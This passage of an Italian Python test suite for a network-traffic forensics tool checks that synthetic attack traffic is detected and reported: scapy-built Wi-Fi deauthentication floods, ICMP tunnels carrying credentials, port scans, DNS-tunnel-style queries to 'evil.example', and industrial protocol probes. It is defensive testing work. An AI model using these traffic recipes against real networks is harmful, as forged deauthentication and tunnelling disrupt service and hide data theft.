            self.assertIn("frammenti IP", big["meaning"])
            # payload della conversazione e del problema (senza UID): i frammenti si ricompongono
            q = "?ip=192.168.10.5&peer=192.168.10.1&proto=icmp"
            flow = client.get(url + "/flow-payload" + q).json()
            stream = flow[0]["streams"][0]
            self.assertIn("Password: [oscurato]", stream["text"])
            self.assertIn("credenziali", stream["indicators"])
            self.assertTrue(any("frammenti IP" in n for n in flow[0]["notes"]))
            self.assertEqual(client.get(url + "/payload?ref=" + big["id"]).json()[0]["streams"][0]["text"], stream["text"])
            self.assertEqual(client.get(url + "/flow-payload?ip=x&peer=y").status_code, 400)
            # bozza senza IA
            d = client.post(url + "/problem-draft", json={"ip": "192.168.10.5", "peer": "192.168.10.1", "proto": "icmp"}, headers=head).json()
            self.assertEqual((d["source"], d["draft"]["category"], d["draft"]["severity"]), ("regole", "Credenziali", "alta"))
            self.assertEqual(client.post(url + "/problem-draft", json={"ip": "192.168.10.5", "peer": "192.168.10.1"}).status_code, 403)
            # bozza con IA (finta): JSON valido, poi risposta non valida -> si resta sulla bozza a regole
            answers = ['Ecco: {"severity": "alta", "category": "Possibile C2", "title": "Tunnel ICMP", "meaning": "dati nei ping", "action": "isola"}',
                       "non so"]
            def fake(path_, payload=None, timeout=0):
                if path_ == "/v1/models":
                    return {"data": [{"id": "finto"}]}
                if path_ == "/api/v0/models":
                    raise ai.AIError("404")
                return {"choices": [{"message": {"content": answers.pop(0)}}]}
            ai.call = fake
            body = {"ip": "192.168.10.5", "peer": "192.168.10.1", "proto": "icmp", "ai": True}
            d = client.post(url + "/problem-draft", json=body, headers=head).json()
            self.assertEqual((d["source"], d["draft"]["title"], d["draft"]["origin"]), ("ia", "Tunnel ICMP", "ia"))
            d2 = client.post(url + "/problem-draft", json=body, headers=head).json()
            self.assertEqual(d2["source"], "regole")
            self.assertIn("ai_error", d2)
            ai.call = real_call
            # problema manuale: id M1, nei conteggi, valutabile, nel fascicolo, con payload; poi si elimina
            before = client.get(url + "/findings").json()["counts"]
            self.assertEqual(client.post(url + "/problems", json={"title": "x"}, headers=head).status_code, 400)
            self.assertEqual(client.post(url + "/problems", json={**d["draft"], "severity": "boh"}, headers=head).status_code, 400)
            made = client.post(url + "/problems", json=d["draft"], headers=head).json()
            self.assertEqual((made["id"], made["manual"], made["origin"]), ("M1", True, "ia"))
            self.assertGreater(made["count"], 10)
            after = client.get(url + "/findings").json()
            self.assertEqual(after["counts"]["alta"], before["alta"] + 1)
            self.assertEqual(client.get(url + "/payload?ref=M1").json()[0]["streams"][0]["text"], stream["text"])
            self.assertEqual(client.put(url + f"/triage/{made['key']}", json={"status": "confermato", "note": "ok"}, headers=head).status_code, 200)
            actor = next(a for a in client.get(url + "/case").json()["actors"] if a["ip"] == "192.168.10.5")
            self.assertIn("M1", actor["problems"])
            self.assertEqual(client.delete(url + "/problems/M1", headers=head).status_code, 200)
            self.assertEqual(client.delete(url + "/problems/M1", headers=head).status_code, 404)
            self.assertEqual(client.get(url + "/findings").json()["counts"], before)
            # traffico visto solo a livello 2 (interfacce/MAC, senza IP): pacchetti, bozza, problema manuale
            macs = "?mac=02:00:00:00:00:05&mac_peer=02:00:00:00:00:01"
            self.assertGreater(client.get(url + "/packets" + macs).json()["total"], 10)
            self.assertEqual(client.get(url + "/packets?mac=zz").status_code, 400)
            body = {"mac": "02:00:00:00:00:05", "mac_peer": "02:00:00:00:00:01"}
            d2 = client.post(url + "/problem-draft", json=body, headers=head).json()
            self.assertEqual((d2["source"], d2["draft"]["category"], d2["draft"]["src"]), ("regole", "Livello 2", ""))
            self.assertGreater(d2["stats"]["packets"], 10)
            self.assertEqual(client.post(url + "/problems", json={**d2["draft"], "filter": {"mac": "nope"}}, headers=head).status_code, 400)
            m2 = client.post(url + "/problems", json=d2["draft"], headers=head).json()
            self.assertEqual((m2["manual"], m2["src"], m2["packet_filter"]["mac"]), (True, None, "02:00:00:00:00:05"))
            self.assertGreater(m2["count"], 10)
            self.assertEqual(client.delete(url + f"/problems/{m2['id']}", headers=head).status_code, 200)
        finally:
            ai.call = real_call
            engine.run_zeek, app.DATA, settings.PATH = real_zeek, real_data, real_path
            settings._cache.clear()

    def test_wifi_80211_networks_deauth_and_mac_only_decode(self):
        """Cattura 802.11 con radiotap: reti, TKIP/aperta, deautenticazioni, EAPOL, MAC e IP dei dati non cifrati."""
        import struct
        import duckdb
        import findings
        import reader
        import wifi
        from scapy.all import RadioTap, Dot11, Dot11Beacon, Dot11Elt, Dot11Deauth, LLC, SNAP, IP, ICMP, Raw
        ap, sta = "f8:14:fe:4d:e6:f1", "c4:1c:ff:4f:3d:54"
        rsn = struct.pack("<H", 1) + b"\x00\x0f\xac\x02" + struct.pack("<H", 2) + b"\x00\x0f\xac\x02\x00\x0f\xac\x04" \
            + struct.pack("<H", 1) + b"\x00\x0f\xac\x02" + struct.pack("<H", 0)
        pkts = [RadioTap() / Dot11(type=0, subtype=5, addr1=sta, addr2=ap, addr3=ap) / Dot11Beacon(cap=0x1c31)
                / Dot11Elt(ID=0, info=b"HTB-Wireless") / Dot11Elt(ID=3, info=b"\x04") / Dot11Elt(ID=48, info=rsn),
                RadioTap() / Dot11(type=0, subtype=8, addr1="ff:ff:ff:ff:ff:ff", addr2="de:ad:be:ef:00:01", addr3="de:ad:be:ef:00:01")
                / Dot11Beacon(cap=0x0401) / Dot11Elt(ID=0, info=b"Open")]
        pkts += [RadioTap() / Dot11(type=0, subtype=12, addr1=sta, addr2=ap, addr3=ap) / Dot11Deauth(reason=7) for _ in range(20)]
        pkts += [RadioTap() / Dot11(type=2, subtype=0, FCfield=2, addr1=sta, addr2=ap, addr3=ap) / LLC() / SNAP(code=0x888e) / Raw(bytes(22))
                 for _ in range(4)]
        pkts.append(RadioTap() / Dot11(type=2, subtype=0, FCfield=2, addr1=sta, addr2=ap, addr3="aa:bb:cc:00:00:01")
                    / LLC() / SNAP() / IP(src="10.0.0.1", dst="10.0.0.2") / ICMP())
        for i, p in enumerate(pkts):
            p.time = 1700000000 + i
        path = self.dir / "w.pcap"
        wrpcap(str(path), pkts, linktype=127)
        rec = wifi.record(bytes(pkts[0]), 127)
        self.assertEqual((rec["ssid"], rec["channel"], rec["security"], rec["ciphers"], rec["group_cipher"]),
                         ("HTB-Wireless", 4, "WPA2-PSK", "CCMP,TKIP", "TKIP"))
        self.assertEqual(reader.decode(bytes(pkts[2]), 127)[-2:], (ap, sta))          # solo livello 2: MAC, senza IP
        self.assertEqual(reader.decode(bytes(pkts[-1]), 127)[:2], ("10.0.0.1", "10.0.0.2"))  # IP nei dati non cifrati
        work = self.dir / "w"
        work.mkdir()
        info = {}
        engine.build_index(path, work, info=info)
        self.assertEqual(info["wifi_frames"], 26)
        found = findings.detect(duckdb.connect(":memory:"), work / "packets.duckdb")
        titles = [f["title"] for f in found["items"]]
        self.assertEqual(found["skipped"], [])
        self.assertTrue(any("TKIP" in x and "HTB-Wireless" in x for x in titles), titles)
        self.assertTrue(any("rete aperta" in x for x in titles), titles)
        self.assertTrue(any("deautenticazione" in x for x in titles), titles)
        self.assertTrue(any("Handshake WPA" in x for x in titles), titles)
        import ai as _ai
        text = "Frame 1: Packet\n    IEEE 802.11\n        SSID: HTB\n" + "            x\n                bit\n0000  50 00 00\n"
        digest = _ai.packet_digest(text)
        self.assertIn("SSID: HTB", digest)
        self.assertNotIn("0000  50", digest)
        deauth = next(f for f in found["items"] if "deautenticazione" in f["title"])
        self.assertEqual(deauth["packet_filter"], {"mac": ap, "mac_peer": sta})
        import dossier
        db = duckdb.connect(":memory:")
        db.execute(f"ATTACH '{work / 'packets.duckdb'}' AS pk (READ_ONLY)")
        d = dossier.build_mac(db, ap, found["items"], {}, True)
        self.assertEqual(d["kind"], "mac")
        self.assertEqual(d["l2"]["packets"], 25)
        self.assertEqual([x["mac"] for x in d["l2"]["peers"]], [sta])
        self.assertEqual(d["wifi"]["networks"][0]["ssid"], "HTB-Wireless")
        self.assertEqual(d["wifi"]["deauth"], 20)
        self.assertTrue(any("deautenticazione" in x["title"] for x in d["chronology"]))
        self.assertIn("HTB-Wireless", dossier.as_text(d))
        self.assertEqual(dossier.build_mac(db, "00:00:00:00:00:09", [], {}, True)["l2"], None)

    def test_industrial_protocols_detected_and_inferred_from_port(self):
        import duckdb
        import app
        import ics
        db = duckdb.connect(":memory:")
        db.execute('CREATE TABLE zeek_conn (ts DOUBLE, uid VARCHAR, "id.orig_h" VARCHAR, "id.resp_h" VARCHAR, "id.resp_p" INTEGER, proto VARCHAR, service VARCHAR, orig_bytes BIGINT, resp_bytes BIGINT)')
        rows = [(1, "a", "10.0.0.1", "10.0.0.9", 502, "tcp", "modbus", 10, 20),
                (2, "b", "10.0.0.2", "10.0.0.9", 502, "tcp", None, 5, 5),
                (3, "c", "10.0.0.3", "10.0.0.8", 102, "tcp", "", 1, 1),
                (4, "d", "10.0.0.3", "10.0.0.7", 80, "tcp", "http", 1, 1),
                (5, "e", "10.0.0.66", "10.0.0.9", 502, "tcp", None, 0, 0),
                (6, "f", "10.0.0.66", "10.0.0.8", 9999, "tcp", None, 0, 0)]
        db.executemany("INSERT INTO zeek_conn VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?)", rows)
        cols = {r[0] for r in db.execute("DESCRIBE zeek_conn").fetchall()}
        out = {r["name"]: r for r in app.industrial(db, cols, app.bytes_sql(cols))}
        self.assertEqual(out["Modbus"]["conns"], 3)
        self.assertEqual((out["Modbus"]["detected"], out["Modbus"]["inferred"], out["Modbus"]["attempts"]), (1, 1, 1))
        self.assertEqual(out["S7comm (Siemens)"]["inferred"], 1)
        self.assertNotIn("HTTP", out)
        labels = dict(db.execute(f"SELECT uid, {ics.service_label_sql(cols, app.bytes_sql(cols))} FROM zeek_conn").fetchall())
        self.assertEqual((labels["a"], labels["b"], labels["d"]), ("modbus", "Modbus (da porta)", "http"))
        self.assertEqual((labels["e"], labels["f"]), (ics.NO_DATA_LABEL, ics.NO_DATA_LABEL))  # scansione su 502 e porta qualunque senza dati

    def test_port_lookup_builtin_and_iana_cache(self):
        import io
        import tempfile
        import ports
        self.assertEqual(ports.lookup(502, "tcp")["name"], "modbus")
        self.assertEqual(ports.lookup(55555, "tcp")["name"], "porta dinamica")
        self.assertEqual(ports.lookup(12345, "tcp")["name"], "")  # sconosciuta: nessun nome inventato
        csv_data = b"Service Name,Port Number,Transport Protocol,Description\nexample-svc,12345,tcp,Servizio di prova\n"

        class Res(io.BytesIO):
            def __enter__(self): return self
            def __exit__(self, *a): return False
        with tempfile.TemporaryDirectory() as tmp:
            old = ports.IANA_FILE
            ports.IANA_FILE = Path(tmp) / "iana.csv"
            try:
                self.assertEqual(ports.update_iana(lambda req, timeout: Res(csv_data)), 1)
                found = ports.lookup(12345, "tcp")
                self.assertEqual((found["name"], found["source"]), ("example-svc", "registro IANA"))
                with self.assertRaises(ValueError):
                    ports.update_iana(lambda req, timeout: Res(b"<html>no</html>"))
            finally:
                ports.IANA_FILE = old
                ports._iana = None
        self.assertTrue(all(l["url"].startswith("https://") for l in ports.lookup(4001, "tcp")["links"]))

    def test_port_stats_for_ai(self):
        import duckdb
        import app
        import diagnose
        db = duckdb.connect(":memory:")
        db.execute('CREATE TABLE zeek_conn (ts DOUBLE, uid VARCHAR, "id.orig_h" VARCHAR, "id.resp_h" VARCHAR, "id.resp_p" INTEGER, proto VARCHAR, service VARCHAR, conn_state VARCHAR, orig_bytes BIGINT, resp_bytes BIGINT)')
        db.executemany("INSERT INTO zeek_conn VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?)", [
            (1, "a", "1.1.1.1", "10.0.0.1", 4001, "tcp", None, "SF", 100, 100), (2, "b", "1.1.1.1", "10.0.0.2", 4001, "tcp", None, "S0", 60, 0)])
        cols = {r[0] for r in db.execute("DESCRIBE zeek_conn").fetchall()}
        st = diagnose.port_stats(db, cols, app.bytes_sql(cols), "tcp", 4001)
        self.assertEqual((st["connessioni"], st["con_dati"], st["senza_dati"], st["destinazioni"]), (2, 1, 1, 2))
        self.assertEqual(st["stati"], {"SF": 1, "S0": 1})

    def test_light_mode_shrinks_prompts_and_tokens(self):
        import ai
        seen = {}
        original_call, original_light = ai.call, ai._load_light
        ai.call = lambda path, payload=None, timeout=None: (seen.update(payload=payload, timeout=timeout) or {"choices": [{"message": {"content": "ok"}}]})
        try:
            ai._load_light = lambda: False
            ai.complete("m", [], max_tokens=2000)
            normal = seen["payload"]["max_tokens"]
            long_text = "riga di prova\n" * 2000
            normal_digest = len(ai.packet_digest(long_text))
            ai._load_light = lambda: True
            ai.complete("m", [], max_tokens=2000)
            self.assertEqual(normal, 2000)
            self.assertLessEqual(seen["payload"]["max_tokens"], 450)
            self.assertLess(len(ai.packet_digest(long_text)), normal_digest)
            self.assertIn("Modalità leggera", ai.system())
            self.assertEqual(ai.lite(1000, 0.4), 400)
            ai._load_light = lambda: False
            self.assertEqual(ai.lite(1000, 0.4), 1000)
        finally:
            ai.call, ai._load_light = original_call, original_light

    def test_severity_orders_are_not_mixed(self):
        self.assertEqual(findings.SEVERITIES[0], "critica")  # l'elenco dei problemi parte dai più gravi
        self.assertEqual(findings.scan_severity(20000, 1, 0), "critica")
        self.assertEqual(findings.scan_severity(10, 1, 0), "bassa")
        self.assertEqual(findings.flood_severity(12, 0), "alta")

    def test_unknown_traffic_report(self):
        import duckdb
        import app
        import diagnose
        db = duckdb.connect(":memory:")
        db.execute('CREATE TABLE zeek_conn (ts DOUBLE, uid VARCHAR, "id.orig_h" VARCHAR, "id.resp_h" VARCHAR, "id.resp_p" INTEGER, proto VARCHAR, service VARCHAR, conn_state VARCHAR, orig_bytes BIGINT, resp_bytes BIGINT)')
        db.executemany("INSERT INTO zeek_conn VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?)", [
            (1, "a", "1.1.1.1", "10.0.0.1", 445, "tcp", None, "SF", 100, 100),
            (2, "b", "1.1.1.1", "10.0.0.2", 445, "tcp", None, "SF", 100, 100),
            (3, "c", "9.9.9.9", "10.0.0.1", 502, "tcp", None, "S0", 60, 0),
            (4, "d", "9.9.9.9", "10.0.0.2", 502, "tcp", None, "REJ", 60, 40),
            (6, "g", "7.7.7.7", "10.0.0.5", 502, "tcp", None, "SF", 50, 50),
            (5, "e", "1.1.1.1", "10.0.0.3", 80, "tcp", "http", "SF", 10, 10)])
        db.execute("CREATE TABLE zeek_http (ts DOUBLE, uid VARCHAR)"); db.execute("INSERT INTO zeek_http VALUES (1, 'e')")
        db.execute("CREATE TABLE zeek_modbus (ts DOUBLE, uid VARCHAR)"); db.execute("INSERT INTO zeek_modbus VALUES (1, 'g')")
        cols = {r[0] for r in db.execute("DESCRIBE zeek_conn").fetchall()}
        d = diagnose.run(db, cols, app.bytes_sql(cols))
        # g è classificata dal log modbus anche se conn.log ha il servizio vuoto; c e d (S0/REJ con byte di intestazione) sono senza dati
        self.assertEqual((d["total"], d["unknown"], d["unknown_data"], d["unknown_nodata"]), (6, 4, 2, 2))
        self.assertEqual(d["ports_data"][0]["name"], "smb")
        self.assertEqual(d["ports_nodata"][0]["name"], "modbus")
        self.assertEqual(sorted(d["zeek_logs"]), [("http", 1), ("modbus", 1)])
        self.assertIn("senza dati", diagnose.as_text(d))
        ind = {r["name"]: r for r in app.industrial(db, cols, app.bytes_sql(cols))}
        self.assertEqual((ind["Modbus"]["detected"], ind["Modbus"]["attempts"]), (1, 2))

    def test_scans_are_grouped_per_source_with_scaled_severity(self):
        import duckdb
        import findings
        db = duckdb.connect(":memory:")
        db.execute('CREATE TABLE zeek_conn (ts DOUBLE, uid VARCHAR, "id.orig_h" VARCHAR, "id.resp_h" VARCHAR, "id.resp_p" INTEGER, proto VARCHAR, conn_state VARCHAR)')
        rows = [(i, f"A{h}{p}", "10.9.9.9", f"10.0.0.{h}", 1000 + p, "tcp", "S0") for h in range(1, 4) for p in range(1200) for i in [p]]
        rows += [(i, f"B{i}", "10.8.8.8", "10.0.0.50", 2000 + i, "tcp", "REJ") for i in range(25)]
        rows += [(i, f"C{i}", "10.7.7.7", f"10.0.1.{i}", 445, "tcp", "S0") for i in range(30)]
        db.executemany("INSERT INTO zeek_conn VALUES (?, ?, ?, ?, ?, ?, ?)", rows)
        findings.use_settings(None)
        findings.SCAN_MIN = 100
        out = {f["src"]: f for f in findings.scans(db)}
        self.assertNotIn("10.8.8.8", out)  # 25 porte: sotto la soglia di 100
        self.assertNotIn("10.7.7.7", out)
        findings.SCAN_MIN = 20
        out = {f["src"]: f for f in findings.scans(db)}
        self.assertEqual(sorted(out), ["10.7.7.7", "10.8.8.8", "10.9.9.9"])  # una voce per sorgente, non per bersaglio o porta
        self.assertEqual((out["10.9.9.9"]["severity"], out["10.9.9.9"]["title"]), ("alta", "Scansione di porte: 1200 porte provate su 3 host"))
        db.executemany("INSERT INTO zeek_conn VALUES (?, ?, ?, ?, ?, ?, ?)",  # un host, una porta diversa per ogni bersaglio: 60.000 porte
                       [(i, f"D{i}", "10.6.6.6", f"10.1.{i // 250}.{i % 250}", 1024 + i, "tcp", "S0") for i in range(3000)])
        big = {f["src"]: f for f in findings.scans(db)}["10.6.6.6"]
        self.assertEqual((big["severity"], big["title"]), ("critica", "Scansione di porte: 3000 porte su 3000 host"))
        # dimensioni diverse, stessa scala: pochi host ma tante porte, tanti host con una sola porta, tentativi ripetuti
        self.assertEqual([findings.scan_severity(*x) for x in [(25, 1, 25), (300, 1, 300), (600, 1, 600), (1, 101, 101), (1, 30, 30), (1, 101, 60000), (65535, 1, 65535)]],
                         ["bassa", "bassa", "media", "alta", "bassa", "critica", "critica"])
        self.assertEqual([findings.flood_severity(s, n) for s, n in [(2, 60), (5, 60), (11, 60), (12, 60), (60, 60), (1, 20000)]],
                         ["bassa", "media", "media", "alta", "critica", "critica"])
        self.assertEqual(findings.flood_severity(1, 1500, floor=2), "alta")
        self.assertEqual((out["10.8.8.8"]["severity"], out["10.8.8.8"]["dst"]), ("bassa", "10.0.0.50"))
        self.assertEqual((out["10.7.7.7"]["severity"], out["10.7.7.7"]["title"]), ("bassa", "Scansione di rete sulla porta 445: 30 host"))

    def test_outbound_scans_from_my_hosts_are_softened(self):
        import duckdb
        import findings
        db = duckdb.connect(":memory:")
        db.execute('CREATE TABLE zeek_conn (ts DOUBLE, uid VARCHAR, "id.orig_h" VARCHAR, "id.resp_h" VARCHAR, "id.resp_p" INTEGER, proto VARCHAR, conn_state VARCHAR)')
        db.executemany("INSERT INTO zeek_conn VALUES (?, ?, ?, ?, ?, ?, ?)",
                       [(i, f"O{i}", "10.5.5.5", f"8.8.{i // 250}.{i % 250}", 443, "tcp", "S0") for i in range(600)] +  # mio host -> solo esterni
                       [(i, f"I{i}", "10.6.6.6", f"10.0.{i // 250}.{i % 250}", 443, "tcp", "S0") for i in range(600)] +  # mio host -> interni
                       [(i, f"X{i}", "9.9.9.9", f"10.0.{i // 250}.{i % 250}", 443, "tcp", "S0") for i in range(600)])  # esterno -> interni
        findings.use_settings(None)
        findings.SCAN_MIN = 20
        try:
            findings.SCAN_OUT = "normal"
            normal = {f["src"]: f["severity"] for f in findings.scans(db)}
            findings.SCAN_OUT = "lower"
            lower = {f["src"]: f["severity"] for f in findings.scans(db)}
            findings.SCAN_OUT = "ignore"
            ignored = {f["src"]: f["severity"] for f in findings.scans(db)}
        finally:
            findings.SCAN_OUT = "lower"
        self.assertEqual(sorted(normal), ["10.5.5.5", "10.6.6.6", "9.9.9.9"])
        self.assertEqual(normal["10.5.5.5"], "alta")
        self.assertEqual(lower["10.5.5.5"], "media")  # un livello in meno solo per l'uscita dal perimetro
        self.assertEqual((lower["10.6.6.6"], lower["9.9.9.9"]), (normal["10.6.6.6"], normal["9.9.9.9"]))
        self.assertNotIn("10.5.5.5", ignored)
        self.assertIn("10.6.6.6", ignored)

    def test_exposed_servers_and_outbound_list(self):
        import duckdb
        import findings
        import settings
        self.assertEqual(settings.parse_ports("80, 443,8000-8002"), [(80, 80), (443, 443), (8000, 8002)])
        st = settings.State({"perimeter": [{"net": "10.0.0.0/8", "note": ""}], "trusted": [],
                             "exposed": settings.clean_exposed([{"net": "10.0.0.5", "ports": "80,443", "note": "web"}, {"net": "10.0.0.9", "ports": "", "note": "tutto"}]),
                             "outbound": [{"net": "10.5.5.5", "note": "uffici"}]})
        self.assertTrue(st.is_exposed("10.0.0.5", 443))
        self.assertFalse(st.is_exposed("10.0.0.5", 22))
        self.assertTrue(st.is_exposed("10.0.0.9", 22))
        self.assertFalse(st.is_exposed("10.0.0.7", 80))
        db = duckdb.connect(":memory:")
        db.execute('CREATE TABLE zeek_conn (ts DOUBLE, uid VARCHAR, "id.orig_h" VARCHAR, "id.resp_h" VARCHAR, "id.resp_p" INTEGER, proto VARCHAR, conn_state VARCHAR)')
        rows = [(1, "a", "8.8.8.8", "10.0.0.5", 443, "tcp", "SF"), (2, "b", "8.8.8.8", "10.0.0.5", 22, "tcp", "SF"),
                (3, "c", "8.8.4.4", "10.0.0.7", 80, "tcp", "SF")]
        rows += [(10 + i, f"O{i}", "10.5.5.5", f"8.8.{i // 250}.{i % 250}", 443, "tcp", "S0") for i in range(600)]
        db.executemany("INSERT INTO zeek_conn VALUES (?, ?, ?, ?, ?, ?, ?)", rows)
        try:
            findings.use_settings(st)
            st.install(db)
            findings.SCAN_MIN = 20
            findings.SCAN_OUT = "normal"
            titles = [f["title"] for f in findings.unlisted_inbound(db)]
            self.assertEqual(len(titles), 2)
            self.assertTrue(any("10.0.0.5:22" in t for t in titles) and any("10.0.0.7:80" in t for t in titles))
            self.assertEqual([f for f in findings.scans(db) if f["src"] == "10.5.5.5"], [])  # in elenco uscita: mai scanner
            findings.use_settings(settings.State({"perimeter": [], "trusted": []}))
            self.assertEqual(list(findings.unlisted_inbound(db)), [])  # senza elenco nessun controllo
        finally:
            findings.use_settings(None)

    def test_correlation_story_report_and_ai(self):
        import ai
        import correlate
        import duckdb
        import fascicolo
        import report
        db = duckdb.connect(":memory:")
        db.execute('CREATE TABLE zeek_conn (ts DOUBLE, uid VARCHAR, "id.orig_h" VARCHAR, "id.resp_h" VARCHAR, "id.resp_p" INTEGER, proto VARCHAR, '
                   'conn_state VARCHAR, service VARCHAR, orig_ip_bytes BIGINT, resp_ip_bytes BIGINT)')
        db.executemany("INSERT INTO zeek_conn VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?)",
                       [(100 + i, f"C{i}", "10.0.0.3", "10.0.0.5", 80, "tcp", "SF", "http", 400, 300) for i in range(5)]
                       + [(90, "S1", "203.0.113.9", "10.0.0.5", 22, "tcp", "S0", None, 60, 0), (200, "X1", "10.0.0.5", "10.0.0.9", 445, "tcp", "SF", None, 900, 900)])
        db.execute('CREATE TABLE zeek_http (ts DOUBLE, uid VARCHAR, "id.orig_h" VARCHAR, "id.resp_h" VARCHAR, method VARCHAR, host VARCHAR, uri VARCHAR, '
                   'status_code INTEGER, user_agent VARCHAR)')
        db.executemany("INSERT INTO zeek_http VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?)",
                       [(100 + i, f"C{i}", "10.0.0.3", "10.0.0.5", "GET", "10.0.0.5", "/x?cookie=abc", 200, "Mozilla") for i in range(5)])
        def F(i, sev, cat, title, src, dst, first, **kw):
            return {"id": f"P{i}", "severity": sev, "category": cat, "title": title, "meaning": "m", "action": f"azione {i}", "src": src, "dst": dst,
                    "first": first, "last": first + 5, "count": 5, "uids": [], "table": "zeek_conn", "search": src, **kw}
        items = [F(1, "alta", "Attacchi web", "Cookie inviato in un parametro: 5 richieste", "10.0.0.3", "10.0.0.5", 100, reverse=True),
                 F(2, "media", "Ricognizione", "Scansione di porte: 30 porte provate", "203.0.113.9", "10.0.0.5", 90),
                 F(3, "alta", "Accessi", "Accessi SSH ripetuti", "10.0.0.5", "10.0.0.9", 200)]
        case = fascicolo.build(items, fascicolo.load(self.dir))
        roles = {a["ip"]: a["role"] for a in case["actors"]}
        self.assertEqual((roles["10.0.0.5"], roles["10.0.0.3"]), ("attaccante", "bersaglio"))  # reverse: la vittima è 10.0.0.3
        why = {a["ip"]: " ".join(a["why"]) for a in case["actors"]}
        self.assertIn("browser ha inviato", why["10.0.0.3"])
        self.assertIn("server di raccolta", why["10.0.0.5"])
        st = correlate.build(db, items, case, fascicolo.phase_of)
        st["overview"] = correlate.overview(db, {"packets": 99})
        st["overview_text"] = correlate.overview_text(st["overview"])
        self.assertEqual(len(st["incidents"]), 1)  # tutti collegati dagli host condivisi
        inc = st["incidents"][0]
        self.assertTrue(any("10.0.0.3 → 10.0.0.5" in f and "5 stabilite" in f for f in inc["facts"]))
        self.assertTrue(any("HTTP" in f and "x?cookie=abc".replace("x?", "/x?") in f for f in inc["facts"]))
        self.assertTrue(any(e["type"] == "problema" for e in inc["events"]) and any(e["type"] == "http" for e in inc["events"]))
        self.assertTrue(any("bersaglio e poi come sorgente" in line for line in st["links"]))  # pivot: 10.0.0.5
        self.assertIn("Accesso", inc["sequence"])
        self.assertIn("connessioni", st["overview_text"])
        calls = []
        orig = ai.complete
        ai.complete = lambda name, messages, **kw: calls.append(messages[-1]["content"]) or {"content": "testo IA"}
        ai.model = lambda preferred="": "m"
        try:
            res = ai.report(items, lambda f: [{"uid": "C0"}], story=st, hosts=lambda ip: "HOST " + ip)
        finally:
            ai.complete = orig
        self.assertEqual(len(res["incidents"]), 1)
        self.assertTrue(any("INCIDENTE 1" in c and "Cronologia" in c for c in calls))  # l'IA riceve la cronologia unica
        self.assertFalse(any("problemi_collegati" in c for c in calls))  # i problemi già spiegati da un incidente non si ripetono uno per uno
        self.assertEqual(res["details"], [])
        calls.clear()
        ai.complete = lambda name, messages, **kw: calls.append(messages[-1]["content"]) or {"content": "testo IA"}
        try:
            alone = ai.report(items, lambda f: [{"uid": "C0"}], story={"incidents": [], "links": []}, hosts=lambda ip: "HOST " + ip)
        finally:
            ai.complete = orig
        self.assertTrue(any("problemi_collegati" in c for c in calls))  # senza incidente, i problemi importanti vengono approfonditi
        self.assertTrue(alone["details"])
        pdf = report.build({"name": "t.pcap", "sha256": "x", "packets": 9, "zeek_tables": {"zeek_conn": 7}},
                           {"items": items, "counts": {"critica": 0, "alta": 2, "media": 1, "bassa": 0}, "skipped": []},
                           {}, res, case, st)
        self.assertTrue(pdf.startswith(b"%PDF"))
        plain = report.build({"name": "t.pcap", "sha256": "x", "packets": 9, "zeek_tables": {}},
                             {"items": items, "counts": {"critica": 0, "alta": 2, "media": 1, "bassa": 0}, "skipped": []}, {}, None, case, st)
        self.assertGreater(len(plain), 3000)

    def test_discover_candidates(self):
        import discover
        import duckdb
        db = duckdb.connect(":memory:")
        db.execute('CREATE TABLE zeek_conn (ts DOUBLE, uid VARCHAR, "id.orig_h" VARCHAR, "id.resp_h" VARCHAR, "id.resp_p" INTEGER, proto VARCHAR, '
                   'conn_state VARCHAR, duration DOUBLE, orig_bytes BIGINT, resp_bytes BIGINT)')
        rows = [(1, "a", "10.0.0.2", "8.8.4.4", 443, "tcp", "SF", 5.0, 9_000_000, 20_000),        # upload molto sbilanciato verso l'esterno
                (2, "b", "10.0.0.3", "8.8.8.8", 443, "tcp", "SF", 1.0, 1000, 5000),               # normale
                (3, "c", "10.0.0.4", "8.8.8.9", 21, "tcp", "SF", 1.0, 100, 100),                  # FTP in chiaro verso l'esterno
                (4, "d", "10.0.0.6", "1.2.3.4", 31337, "tcp", "SF", 1.0, 10, 10), (5, "e", "10.0.0.6", "1.2.3.4", 31337, "tcp", "SF", 1.0, 10, 10),
                (6, "f", "10.0.0.6", "1.2.3.4", 31337, "tcp", "SF", 1.0, 10, 10),                 # porta insolita ripetuta
                (7, "g", "10.0.0.7", "8.8.1.1", 443, "tcp", "SF", 7200.0, 100, 100)]              # sessione di 2 ore
        db.executemany("INSERT INTO zeek_conn VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?)", rows)
        db.execute('CREATE TABLE zeek_http (ts DOUBLE, "id.orig_h" VARCHAR, "id.resp_h" VARCHAR, method VARCHAR, uri VARCHAR, user_agent VARCHAR, status_code INTEGER)')
        db.execute("INSERT INTO zeek_http VALUES (1, '10.0.0.8', '9.9.9.9', 'GET', '/', 'python-requests/2.31', 200)")
        db.execute('CREATE TABLE zeek_dns (ts DOUBLE, "id.orig_h" VARCHAR, "id.resp_h" VARCHAR, query VARCHAR)')
        db.executemany("INSERT INTO zeek_dns VALUES (?, ?, ?, ?)", [(i, "10.0.0.9", "10.0.0.1", f"x{'q7z9kd8s3jf0w2mv' * 1}{i}.evil.example") for i in range(4)])
        cls = lambda o, r, proto, hist: ("outbound" if not r.startswith("10.") else "interna", False)  # noqa: E731
        found = {(c["ip"], c["peer"]): c for c in discover.find(db, [], cls, 20)}
        self.assertIn(("10.0.0.2", "8.8.4.4"), found)
        self.assertIn("invia", found[("10.0.0.2", "8.8.4.4")]["reasons"][0])
        self.assertIn(("10.0.0.4", "8.8.8.9"), found)
        self.assertIn(("10.0.0.6", "1.2.3.4"), found)
        self.assertIn(("10.0.0.7", "8.8.1.1"), found)
        self.assertIn(("10.0.0.8", "9.9.9.9"), found)       # User-Agent da strumento
        self.assertIn(("10.0.0.9", "10.0.0.1"), found)      # DNS casuali: il peer è il resolver
        self.assertNotIn(("10.0.0.3", "8.8.8.8"), found)    # traffico normale non proposto
        covered = [{"src": "10.0.0.2", "dst": "8.8.4.4"}]   # già spiegato da un problema: non si riproporrà
        self.assertNotIn(("10.0.0.2", "8.8.4.4"), {(c["ip"], c["peer"]) for c in discover.find(db, covered, cls, 20)})

    def test_type_rule_does_not_hide_critical(self):
        import triage
        res = {"items": [{"key": "a", "severity": "bassa", "src": "1.1.1.1", "title": "Scansione di porte: 30 porte provate"},
